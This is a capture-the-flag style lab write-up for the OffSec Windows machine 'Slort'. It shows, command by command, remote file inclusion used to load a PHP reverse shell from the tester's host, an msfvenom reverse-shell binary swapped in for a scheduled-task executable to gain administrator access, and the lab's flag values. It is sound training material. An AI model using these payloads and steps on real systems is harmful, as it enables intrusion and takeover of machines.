# Lab Report - Slort


# Overview 
---
- **Difficulty**: Intermediate
- **Community Rating**: Intermediate
- **Platform**: Windows
- **Link**: https://portal.offsec.com/machine/slort-269/overview/details

## Resolution Summary 
---
A Remote File Inclusion vulnerability on a web application running on port 8000 leads to a RCE on the target. Afterwards, weak permissions on a binary used to run a scheduled task as administrator allowed us to escalate our privileges to local administrator. 

# Information Gathering 
---
- To begin with, we performed an Nmap scan in order to reveal available services on the target. We found a web application running on port 8000:
```bash
sudo nmap 192.168.144.53 -p- -vv
```
<p align="center">
  <img src="./assets/Screenshots/1.png" />
</p>


- The web application on port 8000 was a XAMPP install. Since there were no other visible clues, we enumerated web directories and found the `/site` directory: 
```bash
ffuf -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-small.txt:FUZZ -u http://192.168.144.53:8080/FUZZ -t 180 -ic
```
<p align="center">
  <img src="./assets/Screenshots/2.png" />
</p>


- We stumbled upon another web application. When inspecting the URL, we noticed that local files seemed to be included via the `page` parameter: 
```bash
http://192.168.144.53:8080/site/index.php?page=main.php
```
<p align="center">
  <img src="./assets/Screenshots/3.png" />
</p>


# Exploitation 
---
- We tested for Local File Inclusion vulnerability and we were able to include the `C:\Windows\win.ini` file, allowing us to confirm the flaw: 
```bash
http://192.168.144.53:8080/site/index.php?page=C:\Windows\win.ini
```
<p align="center">
  <img src="./assets/Screenshots/4.png" />
</p>


- Furthermore, we tested for Remote File Inclusion, and we could successfully catch a connection attempt to our device.
- First, we set up a listener: 
```bash
sudo nc -lnvp 80
```

- Then we triggered a request to our machine on port 80, confirming that Remote File Inclusion was possible: 
```bash
http://192.168.144.53:8080/site/index.php?page=http://192.168.45.219/test
```
<p align="center">
  <img src="./assets/Screenshots/5.png" />
</p>


- Knowing that, we aimed at serving a PHP reverse shell in order to gain a shell on the target machine.
- First, we set up a listener: 
```bash
penelope -p 80
```

- Next, we set up a python HTTP server to serve our payload:
```bash
python3 -m http.server 443
```

- Following that, we used [Ivan Sincek PHP reverse shell](https://github.com/ivan-sincek/php-reverse-shell). 
- We triggered its execution from the web application via the RFI vulnerability and gained a shell on the target: 
```bash
http://192.168.144.53:8080/site/index.php?page=http://192.168.45.219:443/php_reverse_shell.php
```
<p align="center">
  <img src="./assets/Screenshots/6.png" />
</p>


# Privilege Escalation 
---
- Once having a foothold on the target, we discovered a supposed scheduled task under `C:\Backup`: 
```powershell
cd C:\Backup
ls
cat info.txt
```
<p align="center">
  <img src="./assets/Screenshots/7.png" />
</p>


- Side Note: We restarted the lab in the mean time, hence why IP addresses are different in the rest of the writeup.

- Therefore, we generated a reverse shell: 
```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.45.210 LPORT=443 -f exe -o TFTP.EXE
```
<p align="center">
  <img src="./assets/Screenshots/8.png" />
</p>


- We set up a python HTTP server: 
```bash
python3 -m http.server 21
```

- Then we created a backup of the targeted binary and downloaded our reverse shell on the target: 
```powershell
move TFTP.EXE TFTP.EXE.bak
invoke-webrequest http://192.168.45.210:21/TFTP.EXE -usebasicparsing -outfile C:\Backup\TFTP.EXE
```
<p align="center">
  <img src="./assets/Screenshots/9.png" />
</p>


- Finally, we set up a listener and were able to gain a shell session as `administrator`: 
```bash
penelope -p 443
whoami
```
<p align="center">
  <img src="./assets/Screenshots/10.png" />
</p>


- We finished by collecting the flags: 
```powershell
cat C:\Users\rupert\Desktop\local.txt; cat C:\Users\administrator\Desktop\proof.txt; whoami; ipconfig
```
<p align="center">
  <img src="./assets/Screenshots/11.png" />
</p>


# Trophy 
---
**local.txt → `992ca0ca52b3090d1545597b63782e7f`**  

**proof.txt → `eb0c363895535705d49a7989ef9da703`**
